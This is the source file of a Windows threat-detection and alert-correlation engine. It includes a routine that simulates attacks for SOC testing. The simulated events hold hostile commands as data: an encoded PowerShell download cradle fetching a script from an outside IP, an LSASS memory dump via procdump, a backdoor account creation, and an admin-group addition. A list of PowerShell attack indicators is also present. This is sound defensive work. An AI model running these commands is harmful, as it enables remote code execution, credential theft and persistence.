"""WARDEN Threat Detection & Alert Correlation Engine.

Evaluates normalized UTC Windows Security & Sysmon events with contextual
false-positive guards, dynamic confidence scoring, duplicate prevention,
and multi-stage alert correlation.
"""

from collections import defaultdict
from datetime import datetime, timedelta, timezone
import hashlib
import json
import uuid
from typing import Any, Dict, List, Optional, Tuple
from sqlalchemy.exc import IntegrityError
from sqlalchemy.orm import Session

from app.models import Alert, DetectionRule, EndpointAsset, SecurityEvent, ThreatIOC


SUSPICIOUS_PS_INDICATORS = (
    "-enc",
    "-encodedcommand",
    "invoke-expression",
    "iex ",
    "iex(",
    "downloadstring",
    "frombase64string",
    "-w hidden",
    "-windowstyle hidden",
    "bypass",
    "net.webclient",
    "start-bitstransfer",
)

PRIVILEGED_GROUPS = ("administrators", "domain admins", "enterprise admins", "schema admins", "backup operators")
SYSTEM_ACCOUNTS = ("system", "local service", "network service", "dwm-1", "umfd-0", "anonymous logon")
AUTHORIZED_PROVISIONERS = ("svc_iam_provisioner", "aadconnect", "idm_sync")

RECOMMENDED_STEPS_BY_RULE: Dict[str, List[str]] = {
    "brute_force_login": [
        "Block or rate-limit the offending source IP at the perimeter firewall/VPN.",
        "Verify whether any targeted accounts experienced a subsequent Event ID 4624 logon.",
        "Enforce account lockout policy and MFA on externally exposed RDP/SMB endpoints.",
        "Check Threat Intelligence module for known scanner or botnet reputation on the source IP.",
    ],
    "multiple_failed_auth": [
        "Contact the targeted user to confirm whether login attempts were legitimate or password spraying.",
        "Review source IPs across all Event ID 4625/4771 entries for distributed spray patterns.",
        "Temporarily reset credentials or revoke active Kerberos/SSO sessions if compromise is suspected.",
    ],
    "suspicious_powershell": [
        "Decode any Base64 or obfuscated PowerShell payload from Event ID 4104 ScriptBlockText.",
        "Isolate the endpoint if outbound C2 connections (Sysmon Event ID 3) follow execution.",
        "Inspect parent process lineage (Sysmon Event ID 1) for Office/browser/WMI spawning.",
        "Verify PowerShell Constrained Language Mode and AMSI telemetry status.",
    ],
    "privilege_escalation": [
        "Verify change-management approval for privileged group additions (4728/4732).",
        "Audit Event ID 4672 / Sysmon Event ID 10 (LSASS access) for credential dumping tools (e.g., Mimikatz).",
        "Revoke unauthorized group memberships and rotate KRBTGT/admin credentials if confirmed malicious.",
    ],
    "unauthorized_account_creation": [
        "Confirm with IT Identity Management whether the newly created account (Event ID 4720) was authorized.",
        "Check for follow-on Event ID 4722 (enabled) and 4732 (added to local Administrators).",
        "Disable the unauthorized account immediately and inspect the creator session.",
    ],
    "suspicious_user_login": [
        "Cross-reference source IP against Threat Intelligence feeds and GeoIP location.",
        "Validate off-hours or RDP (Logon Type 10) access directly with the user and manager.",
        "Inspect post-login process execution on the host for lateral movement or persistence.",
    ],
    "fail_then_success": [
        "Treat as high-probability credential compromise / successful brute force.",
        "Force immediate password reset and terminate all active logon sessions for the user.",
        "Contain the host and review all Sysmon process/network events following the 4624 timestamp.",
    ],
}


def normalize_timestamp_utc(dt: Optional[datetime]) -> datetime:
    """Normalize any naive or offset datetime strictly to UTC."""
    if dt is None:
        return datetime.now(timezone.utc)
    if dt.tzinfo is None:
        return dt.replace(tzinfo=timezone.utc)
    return dt.astimezone(timezone.utc)


def compute_event_hash(
    timestamp: datetime,
    event_id: int,
    hostname: str,
    username: str,
    source_ip: Optional[str],
    command_line: Optional[str],
    description: str,
) -> str:
    """Deterministic SHA-256 fingerprint for duplicate event prevention."""
    ts_utc = normalize_timestamp_utc(timestamp).replace(microsecond=0).isoformat()
    canonical = "|".join([
        ts_utc,
        str(event_id),
        (hostname or "").strip().lower(),
        (username or "").strip().lower(),
        (source_ip or "").strip().lower(),
        (command_line or "").strip(),
        (description or "").strip(),
    ])
    return hashlib.sha256(canonical.encode("utf-8")).hexdigest()


def sync_endpoint_from_event(db: Session, ev: SecurityEvent) -> None:
    """Create or update EndpointAsset inventory record from observed telemetry."""
    if not ev.hostname:
        return
    hostname = ev.hostname.strip()
    ts_utc = normalize_timestamp_utc(ev.timestamp)

    # Check unflushed objects in the current session first (SessionLocal uses autoflush=False)
    asset = next(
        (obj for obj in db.new if isinstance(obj, EndpointAsset) and obj.hostname == hostname),
        None,
    )
    if not asset:
        asset = db.query(EndpointAsset).filter(EndpointAsset.hostname == hostname).first()

    if not asset:
        inferred_os = "Windows Server 2022" if ("DC" in hostname.upper() or "SQL" in hostname.upper()) else "Windows 11 Pro"
        ip = ev.source_ip if _is_private_ip(ev.source_ip) else None
        asset = EndpointAsset(
            hostname=hostname,
            ip_address=ip,
            operating_system=inferred_os,
            sysmon_status="Active",
            forwarder_status="Online",
            monitoring_health="healthy",
            data_source=ev.data_source,
            last_seen=ts_utc,
        )
        try:
            with db.begin_nested():
                db.add(asset)
                db.flush()
            return
        except IntegrityError:
            # Another concurrent worker or prior batch inserted this hostname; load & update it
            asset = db.query(EndpointAsset).filter(EndpointAsset.hostname == hostname).first()
            if not asset:
                return

    if normalize_timestamp_utc(asset.last_seen) < ts_utc:
        asset.last_seen = ts_utc
    if ev.data_source == "splunk_live":
        asset.data_source = "splunk_live"
    if not asset.ip_address and ev.source_ip and _is_private_ip(ev.source_ip):
        asset.ip_address = ev.source_ip


def _is_private_ip(ip: Optional[str]) -> bool:
    if not ip:
        return True
    return (
        ip.startswith("10.")
        or ip.startswith("192.168.")
        or ip.startswith("127.")
        or ip == "::1"
        or any(ip.startswith(f"172.{octet}.") for octet in range(16, 32))
    )


def compute_confidence_score(
    rule: DetectionRule,
    evidence_events: List[SecurityEvent],
    source_ip: Optional[str],
    iocs: Dict[str, ThreatIOC],
) -> int:
    """Compute contextual detection confidence score (35-99)."""
    base_by_sev = {"critical": 74, "high": 68, "medium": 60, "low": 50}
    score = base_by_sev.get(rule.severity, 60)

    ratio = len(evidence_events) / max(rule.threshold, 1)
    if ratio >= 2.0:
        score += 12
    elif ratio >= 1.2:
        score += 6

    if source_ip and source_ip.lower() in iocs:
        ioc = iocs[source_ip.lower()]
        score += 14 if ioc.threat_level == "malicious" else 8

    sources = {e.source_type for e in evidence_events}
    if len(sources) > 1:
        score += 10

    if source_ip and not _is_private_ip(source_ip):
        score += 5

    return max(35, min(99, int(score)))


def _create_alert_if_new(
    db: Session,
    rule: DetectionRule,
    title: str,
    description: str,
    hostname: Optional[str],
    username: Optional[str],
    source_ip: Optional[str],
    evidence_events: List[SecurityEvent],
    iocs: Dict[str, ThreatIOC],
) -> Optional[Alert]:
    cutoff = datetime.now(timezone.utc) - timedelta(minutes=max(rule.time_window_minutes, 15))
    evidence_uids = [e.event_uid for e in evidence_events]
    existing = (
        db.query(Alert)
        .filter(
            Alert.rule_key == rule.rule_key,
            Alert.hostname == hostname,
            Alert.username == username,
            Alert.source_ip == source_ip,
            Alert.status.in_(["new", "acknowledged", "investigating"]),
            Alert.detected_at >= cutoff,
        )
        .first()
    )
    if existing:
        current_uids = json.loads(existing.evidence_event_ids or "[]")
        merged = list(dict.fromkeys(current_uids + evidence_uids))[:30]
        if len(merged) > len(current_uids):
            existing.evidence_event_ids = json.dumps(merged)
        return None

    confidence = compute_confidence_score(rule, evidence_events, source_ip, iocs)
    alert = Alert(
        alert_uid=f"ALT-{uuid.uuid4().hex[:8].upper()}",
        title=title,
        rule_key=rule.rule_key,
        severity=rule.severity,
        status="new",
        source_ip=source_ip,
        username=username,
        hostname=hostname,
        description=description,
        recommended_steps=json.dumps(RECOMMENDED_STEPS_BY_RULE.get(rule.rule_key, ["Investigate host and user telemetry."])),
        evidence_event_ids=json.dumps(evidence_uids[:30]),
        data_source=evidence_events[-1].data_source,
        confidence_score=confidence,
        detected_at=datetime.now(timezone.utc),
    )
    db.add(alert)
    return alert


def correlate_alerts(db: Session, window_minutes: int = 60) -> int:
    """Link related alerts sharing source IP or (username, hostname) into correlation groups."""
    cutoff = datetime.now(timezone.utc) - timedelta(minutes=window_minutes)
    recent_alerts: List[Alert] = (
        db.query(Alert)
        .filter(Alert.detected_at >= cutoff)
        .order_by(Alert.detected_at.asc())
        .all()
    )
    if not recent_alerts:
        return 0

    by_ip: Dict[str, List[Alert]] = defaultdict(list)
    by_user_host: Dict[Tuple[str, str], List[Alert]] = defaultdict(list)
    for a in recent_alerts:
        if a.source_ip and not _is_private_ip(a.source_ip):
            by_ip[a.source_ip].append(a)
        if a.username and a.username != "multiple" and a.hostname:
            by_user_host[(a.username.lower(), a.hostname.lower())].append(a)

    updated_groups = 0
    for cluster in list(by_ip.values()) + list(by_user_host.values()):
        if len(cluster) < 2:
            continue
        existing_gid = next((a.correlation_group_id for a in cluster if a.correlation_group_id), None)
        gid = existing_gid or f"CORR-{uuid.uuid4().hex[:8].upper()}"
        for a in cluster:
            if a.correlation_group_id != gid:
                a.correlation_group_id = gid
                updated_groups += 1
    return updated_groups


def get_correlated_clusters(db: Session) -> List[Dict[str, Any]]:
    """Build correlated attack chain summaries from stored alerts and events."""
    alerts = db.query(Alert).order_by(Alert.detected_at.desc()).all()
    grouped: Dict[str, List[Alert]] = defaultdict(list)

    for a in alerts:
        if a.correlation_group_id:
            grouped[a.correlation_group_id].append(a)

    clusters: List[Dict[str, Any]] = []
    for gid, items in grouped.items():
        items_sorted = sorted(items, key=lambda x: normalize_timestamp_utc(x.detected_at))
        all_ev_uids: List[str] = []
        for it in items_sorted:
            all_ev_uids.extend(json.loads(it.evidence_event_ids or "[]"))
        unique_ev_uids = list(dict.fromkeys(all_ev_uids))
        hosts = sorted({it.hostname for it in items_sorted if it.hostname})
        ips = sorted({it.source_ip for it in items_sorted if it.source_ip})
        users = sorted({it.username for it in items_sorted if it.username and it.username != "multiple"})
        avg_conf = round(sum(it.confidence_score for it in items_sorted) / len(items_sorted))

        clusters.append({
            "correlation_group_id": gid,
            "alert_count": len(items_sorted),
            "avg_confidence": avg_conf,
            "hosts": hosts,
            "source_ips": ips,
            "usernames": users,
            "stages": [it.rule_key for it in items_sorted],
            "alert_uids": [it.alert_uid for it in items_sorted],
            "evidence_event_ids": unique_ev_uids,
            "first_seen": normalize_timestamp_utc(items_sorted[0].detected_at).isoformat(),
            "last_seen": normalize_timestamp_utc(items_sorted[-1].detected_at).isoformat(),
            "alerts": [
                {
                    "id": it.id,
                    "alert_uid": it.alert_uid,
                    "title": it.title,
                    "rule_key": it.rule_key,
                    "severity": it.severity,
                    "status": it.status,
                    "confidence_score": it.confidence_score,
                    "data_source": it.data_source,
                }
                for it in items_sorted
            ],
        })

    return clusters


def run_detection_engine(db: Session, lookback_hours: int = 24) -> List[Alert]:
    """Evaluate recent security events against all enabled detection rules with contextual logic."""
    rules = {r.rule_key: r for r in db.query(DetectionRule).filter(DetectionRule.enabled.is_(True)).all()}
    if not rules:
        return []

    now = datetime.now(timezone.utc)
    global_cutoff = now - timedelta(hours=lookback_hours)
    events: List[SecurityEvent] = (
        db.query(SecurityEvent)
        .filter(SecurityEvent.timestamp >= global_cutoff)
        .order_by(SecurityEvent.timestamp.asc())
        .all()
    )
    if not events:
        return []

    iocs = {
        ioc.indicator.lower(): ioc
        for ioc in db.query(ThreatIOC)
        .filter(ThreatIOC.threat_level.in_(["malicious", "suspicious"]))
        .all()
    }

    created_alerts: List[Alert] = []

    # 1. Brute-force login attempts (Event ID 4625 grouped by source_ip + hostname)
    if "brute_force_login" in rules:
        rule = rules["brute_force_login"]
        window_start = now - timedelta(minutes=rule.time_window_minutes)
        grouped = defaultdict(list)
        for ev in events:
            if ev.event_id == 4625 and ev.source_ip and normalize_timestamp_utc(ev.timestamp) >= window_start:
                grouped[(ev.source_ip, ev.hostname)].append(ev)
        for (src_ip, host), evs in grouped.items():
            if len(evs) >= rule.threshold:
                users = sorted({e.username for e in evs})
                alert = _create_alert_if_new(
                    db,
                    rule,
                    title=f"Brute-Force Login Attempts from {src_ip}",
                    description=(
                        f"Detected {len(evs)} failed Windows logon events (Event ID 4625) from {src_ip} "
                        f"targeting host {host} within {rule.time_window_minutes}m (users: {', '.join(users[:4])})."
                    ),
                    hostname=host,
                    username=users[0] if len(users) == 1 else "multiple",
                    source_ip=src_ip,
                    evidence_events=evs,
                    iocs=iocs,
                )
                if alert:
                    created_alerts.append(alert)

    # 2. Multiple failed authentication attempts (4625/4771/4776 grouped by username)
    if "multiple_failed_auth" in rules:
        rule = rules["multiple_failed_auth"]
        window_start = now - timedelta(minutes=rule.time_window_minutes)
        grouped = defaultdict(list)
        for ev in events:
            if ev.event_id in (4625, 4771, 4776) and normalize_timestamp_utc(ev.timestamp) >= window_start:
                grouped[(ev.username, ev.hostname)].append(ev)
        for (user, host), evs in grouped.items():
            if len(evs) >= rule.threshold:
                ips = sorted({e.source_ip or "local" for e in evs})
                alert = _create_alert_if_new(
                    db,
                    rule,
                    title=f"Multiple Failed Authentication Attempts for '{user}'",
                    description=(
                        f"Account '{user}' recorded {len(evs)} authentication failures across "
                        f"Event IDs {sorted({e.event_id for e in evs})} on {host} from {', '.join(ips[:3])}."
                    ),
                    hostname=host,
                    username=user,
                    source_ip=ips[0],
                    evidence_events=evs,
                    iocs=iocs,
                )
                if alert:
                    created_alerts.append(alert)

    # 3. Suspicious PowerShell execution (4104, 4688, Sysmon 1) — requires suspicious cmd/script indicators
    if "suspicious_powershell" in rules:
        rule = rules["suspicious_powershell"]
        window_start = now - timedelta(minutes=rule.time_window_minutes)
        grouped = defaultdict(list)
        for ev in events:
            if ev.event_id in (4104, 4688, 1) and normalize_timestamp_utc(ev.timestamp) >= window_start:
                cmd = (ev.command_line or "").lower()
                proc = (ev.process_name or "").lower()
                desc = (ev.description or "").lower()
                combined = f"{proc} {cmd} {desc}"
                if ("powershell" in combined or "pwsh" in combined or ev.event_id == 4104) and any(
                    ind in combined for ind in SUSPICIOUS_PS_INDICATORS
                ):
                    grouped[(ev.hostname, ev.username)].append(ev)
        for (host, user), evs in grouped.items():
            if len(evs) >= rule.threshold:
                sample_cmd = (evs[-1].command_line or evs[-1].description)[:180]
                alert = _create_alert_if_new(
                    db,
                    rule,
                    title=f"Suspicious PowerShell Execution on {host}",
                    description=(
                        f"Detected {len(evs)} obfuscated/suspicious PowerShell command(s) by '{user}' on {host}. "
                        f"Sample: {sample_cmd}"
                    ),
                    hostname=host,
                    username=user,
                    source_ip=evs[-1].source_ip,
                    evidence_events=evs,
                    iocs=iocs,
                )
                if alert:
                    created_alerts.append(alert)

    # 4. Privilege escalation indicators — contextualized to avoid Event ID 4672 false positives
    if "privilege_escalation" in rules:
        rule = rules["privilege_escalation"]
        window_start = now - timedelta(minutes=rule.time_window_minutes)
        grouped = defaultdict(list)
        for ev in events:
            if normalize_timestamp_utc(ev.timestamp) < window_start:
                continue
            uname_low = ev.username.lower()
            desc_low = ev.description.lower()
            cmd_low = (ev.command_line or "").lower()
            is_priv_event = False
            if ev.event_id in (4728, 4732) and any(g in f"{desc_low} {cmd_low}" for g in PRIVILEGED_GROUPS):
                is_priv_event = True
            elif ev.event_id == 4672 and not any(sa in uname_low for sa in SYSTEM_ACCOUNTS) and not uname_low.endswith("$"):
                if "sedebugprivilege" in desc_low or "lsass" in desc_low or "escalation" in desc_low:
                    is_priv_event = True
            elif ev.event_id == 10 and "lsass" in f"{desc_low} {cmd_low} {(ev.process_name or '').lower()}":
                is_priv_event = True
            if is_priv_event:
                grouped[(ev.hostname, ev.username)].append(ev)

        for (host, user), evs in grouped.items():
            if len(evs) >= rule.threshold:
                alert = _create_alert_if_new(
                    db,
                    rule,
                    title=f"Privilege Escalation Indicator on {host} ({user})",
                    description=(
                        f"Detected {len(evs)} privilege escalation indicator(s) involving '{user}' on {host} "
                        f"(Event IDs: {sorted({e.event_id for e in evs})}). {evs[-1].description}"
                    ),
                    hostname=host,
                    username=user,
                    source_ip=evs[-1].source_ip,
                    evidence_events=evs,
                    iocs=iocs,
                )
                if alert:
                    created_alerts.append(alert)

    # 5. Unauthorized account creation (Event ID 4720) — excludes approved provisioning accounts
    if "unauthorized_account_creation" in rules:
        rule = rules["unauthorized_account_creation"]
        window_start = now - timedelta(minutes=rule.time_window_minutes)
        grouped = defaultdict(list)
        for ev in events:
            if ev.event_id == 4720 and normalize_timestamp_utc(ev.timestamp) >= window_start:
                desc_low = ev.description.lower()
                if ev.username.lower() in AUTHORIZED_PROVISIONERS or "approved change ticket" in desc_low:
                    continue
                grouped[(ev.hostname, ev.username)].append(ev)
        for (host, user), evs in grouped.items():
            if len(evs) >= rule.threshold:
                alert = _create_alert_if_new(
                    db,
                    rule,
                    title=f"Unauthorized Account Creation Detected on {host}",
                    description=(
                        f"Event ID 4720 account creation triggered {len(evs)} time(s) on {host} "
                        f"associated with '{user}'. {evs[-1].description}"
                    ),
                    hostname=host,
                    username=user,
                    source_ip=evs[-1].source_ip,
                    evidence_events=evs,
                    iocs=iocs,
                )
                if alert:
                    created_alerts.append(alert)

    # 6. Suspicious user login activity — contextualized: IOC match, external RDP, or off-hours external logon
    if "suspicious_user_login" in rules:
        rule = rules["suspicious_user_login"]
        window_start = now - timedelta(minutes=rule.time_window_minutes)
        grouped = defaultdict(list)
        for ev in events:
            if ev.event_id == 4624 and normalize_timestamp_utc(ev.timestamp) >= window_start:
                ip_low = (ev.source_ip or "").lower()
                ioc_hit = iocs.get(ip_low)
                if ioc_hit:
                    ioc_hit.hit_count += 1
                    ioc_hit.last_seen = now
                ts_utc = normalize_timestamp_utc(ev.timestamp)
                external_rdp = (ev.logon_type == 10 and not _is_private_ip(ev.source_ip))
                off_hours_external = (0 <= ts_utc.hour <= 5 and not _is_private_ip(ev.source_ip))
                if ioc_hit or external_rdp or off_hours_external:
                    grouped[(ev.hostname, ev.username, ev.source_ip)].append(ev)

        for (host, user, src_ip), evs in grouped.items():
            if len(evs) >= rule.threshold:
                alert = _create_alert_if_new(
                    db,
                    rule,
                    title=f"Suspicious User Login: '{user}' on {host}",
                    description=(
                        f"Anomalous successful logon (Event ID 4624, LogonType={evs[-1].logon_type or 'N/A'}) "
                        f"for '{user}' from {src_ip or 'unknown'} on {host}."
                    ),
                    hostname=host,
                    username=user,
                    source_ip=src_ip,
                    evidence_events=evs,
                    iocs=iocs,
                )
                if alert:
                    created_alerts.append(alert)

    # 7. Repeated authentication failures followed by successful login (4625 x N -> 4624)
    if "fail_then_success" in rules:
        rule = rules["fail_then_success"]
        window_start = now - timedelta(minutes=rule.time_window_minutes)
        by_user = defaultdict(list)
        for ev in events:
            if ev.event_id in (4625, 4624) and normalize_timestamp_utc(ev.timestamp) >= window_start:
                by_user[(ev.username, ev.hostname)].append(ev)

        for (user, host), evs in by_user.items():
            evs_sorted = sorted(evs, key=lambda x: normalize_timestamp_utc(x.timestamp))
            fail_streak = []
            for ev in evs_sorted:
                if ev.event_id == 4625:
                    fail_streak.append(ev)
                elif ev.event_id == 4624 and len(fail_streak) >= rule.threshold:
                    evidence = fail_streak + [ev]
                    alert = _create_alert_if_new(
                        db,
                        rule,
                        title=f"Successful Login After {len(fail_streak)} Failures ('{user}')",
                        description=(
                            f"Critical correlation: {len(fail_streak)} failed logons (4625) followed by "
                            f"successful logon (4624) for '{user}' on {host} from {ev.source_ip or fail_streak[-1].source_ip}."
                        ),
                        hostname=host,
                        username=user,
                        source_ip=ev.source_ip or fail_streak[-1].source_ip,
                        evidence_events=evidence,
                        iocs=iocs,
                    )
                    if alert:
                        created_alerts.append(alert)
                    fail_streak = []

    # 8. Custom analyst-created detection rules
    for rkey, rule in rules.items():
        if not getattr(rule, "is_custom", False):
            continue
        window_start = now - timedelta(minutes=rule.time_window_minutes)
        target_eids = {int(p.strip()) for p in rule.event_ids.split(",") if p.strip().isdigit()}
        kw = (rule.condition_keyword or "").strip().lower()
        grouped = defaultdict(list)
        for ev in events:
            if normalize_timestamp_utc(ev.timestamp) < window_start:
                continue
            if target_eids and ev.event_id not in target_eids:
                continue
            if kw:
                blob = f"{ev.hostname} {ev.username} {ev.source_ip or ''} {ev.process_name or ''} {ev.command_line or ''} {ev.description}".lower()
                if kw not in blob:
                    continue
            grouped[(ev.hostname, ev.username)].append(ev)

        for (host, user), evs in grouped.items():
            if len(evs) >= rule.threshold:
                alert = _create_alert_if_new(
                    db,
                    rule,
                    title=f"{rule.name} on {host}",
                    description=f"Custom rule '{rule.name}' matched {len(evs)} event(s) for '{user}' on {host}. {evs[-1].description}",
                    hostname=host,
                    username=user,
                    source_ip=evs[-1].source_ip,
                    evidence_events=evs,
                    iocs=iocs,
                )
                if alert:
                    created_alerts.append(alert)

    db.flush()
    correlate_alerts(db)
    db.commit()
    return created_alerts


def simulate_attack_scenario(
    db: Session,
    scenario: str,
    hostname: str,
    username: str,
    source_ip: str,
) -> Dict[str, Any]:
    """Generate synthetic Windows/Sysmon attack telemetry for authorized SOC testing."""
    now = datetime.now(timezone.utc)
    generated_events: List[SecurityEvent] = []

    def add_ev(
        offset_sec: int,
        event_id: int,
        source_type: str,
        channel: str,
        status: str,
        severity: str,
        description: str,
        process_name: Optional[str] = None,
        command_line: Optional[str] = None,
        parent_process: Optional[str] = None,
        logon_type: Optional[int] = None,
    ) -> None:
        ts = now - timedelta(seconds=offset_sec)
        uid = f"EVT-SIM-{uuid.uuid4().hex[:8].upper()}"
        ev_hash = compute_event_hash(ts, event_id, hostname, username, source_ip, command_line, description)
        if db.query(SecurityEvent).filter(SecurityEvent.event_hash == ev_hash).first():
            ts = ts - timedelta(milliseconds=offset_sec + len(generated_events) + 1)
            ev_hash = f"{ev_hash[:56]}{uuid.uuid4().hex[:8]}"
        raw = {
            "EventID": event_id,
            "TimeCreated": ts.isoformat(),
            "Computer": hostname,
            "Channel": channel,
            "TargetUserName": username,
            "IpAddress": source_ip,
            "ProcessName": process_name,
            "CommandLine": command_line,
            "LogonType": logon_type,
            "Simulated": True,
        }
        ev = SecurityEvent(
            event_uid=uid,
            timestamp=ts,
            event_id=event_id,
            source_type=source_type,
            channel=channel,
            hostname=hostname,
            username=username,
            source_ip=source_ip,
            process_name=process_name,
            command_line=command_line,
            parent_process=parent_process,
            logon_type=logon_type,
            status=status,
            severity=severity,
            description=description,
            raw_log=json.dumps(raw),
            data_source="simulated",
            event_hash=ev_hash,
        )
        db.add(ev)
        sync_endpoint_from_event(db, ev)
        generated_events.append(ev)

    if scenario == "brute_force":
        for i in range(6):
            add_ev(
                offset_sec=60 - i * 8,
                event_id=4625,
                source_type="WindowsSecurity",
                channel="Security",
                status="failure",
                severity="high",
                description=f"An account failed to log on attempt #{i + 1} (SubStatus 0xC000006A - Bad Password) from {source_ip}",
                logon_type=3,
            )
    elif scenario == "multiple_failed_auth":
        for i, eid in enumerate([4625, 4771, 4776, 4625, 4771]):
            add_ev(
                offset_sec=50 - i * 9,
                event_id=eid,
                source_type="WindowsSecurity",
                channel="Security",
                status="failure",
                severity="medium",
                description=f"Kerberos/NTLM authentication failure #{i + 1} (Event ID {eid}) for user {username}",
                logon_type=3,
            )
    elif scenario == "suspicious_powershell":
        cmd = "powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA4ADUALgAyADIAMAAuADEAMAAxAC4ANAA3AC8AcwB0AGEAZwBlADEALgBwAHMAMQAnACkA"
        add_ev(
            offset_sec=15,
            event_id=1,
            source_type="Sysmon",
            channel="Microsoft-Windows-Sysmon/Operational",
            status="warning",
            severity="critical",
            description="Sysmon Process Create: Encoded hidden PowerShell spawned from cmd.exe",
            process_name="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            command_line=cmd,
            parent_process="C:\\Windows\\System32\\cmd.exe",
        )
        add_ev(
            offset_sec=10,
            event_id=4104,
            source_type="PowerShell",
            channel="Microsoft-Windows-PowerShell/Operational",
            status="warning",
            severity="critical",
            description="PowerShell ScriptBlock Logging captured IEX DownloadString execution",
            process_name="powershell.exe",
            command_line="IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.47/stage1.ps1')",
        )
    elif scenario == "privilege_escalation":
        add_ev(
            offset_sec=20,
            event_id=4732,
            source_type="WindowsSecurity",
            channel="Security",
            status="warning",
            severity="critical",
            description=f"A member ({username}) was added to security-enabled local group 'Administrators'",
            process_name="net.exe",
            command_line=f"net localgroup Administrators {username} /add",
        )
        add_ev(
            offset_sec=12,
            event_id=10,
            source_type="Sysmon",
            channel="Microsoft-Windows-Sysmon/Operational",
            status="warning",
            severity="critical",
            description="Sysmon ProcessAccessed: Suspicious memory read access to lsass.exe (0x1010)",
            process_name="C:\\Users\\Public\\procdump64.exe",
            command_line="procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp",
        )
    elif scenario == "unauthorized_account":
        add_ev(
            offset_sec=15,
            event_id=4720,
            source_type="WindowsSecurity",
            channel="Security",
            status="warning",
            severity="high",
            description=f"A user account 'svc_backdoor_{username}' was created by {username}",
            process_name="net.exe",
            command_line=f"net user svc_backdoor_{username} P@ssw0rd123! /add",
        )
    elif scenario == "suspicious_login":
        add_ev(
            offset_sec=10,
            event_id=4624,
            source_type="WindowsSecurity",
            channel="Security",
            status="success",
            severity="high",
            description=f"External RDP logon (LogonType 10) succeeded for {username} from threat-intel IP {source_ip}",
            logon_type=10,
        )
    elif scenario == "fail_then_success":
        for i in range(4):
            add_ev(
                offset_sec=80 - i * 15,
                event_id=4625,
                source_type="WindowsSecurity",
                channel="Security",
                status="failure",
                severity="medium",
                description=f"Failed logon attempt #{i + 1} for {username} from {source_ip}",
                logon_type=10,
            )
        add_ev(
            offset_sec=5,
            event_id=4624,
            source_type="WindowsSecurity",
            channel="Security",
            status="success",
            severity="critical",
            description=f"Successful logon (Event ID 4624) for {username} immediately after repeated failures from {source_ip}",
            logon_type=10,
        )

    db.commit()
    new_alerts = run_detection_engine(db, lookback_hours=24)
    return {
        "scenario": scenario,
        "events_generated": len(generated_events),
        "alerts_triggered": len(new_alerts),
        "alert_uids": [a.alert_uid for a in new_alerts],
    }
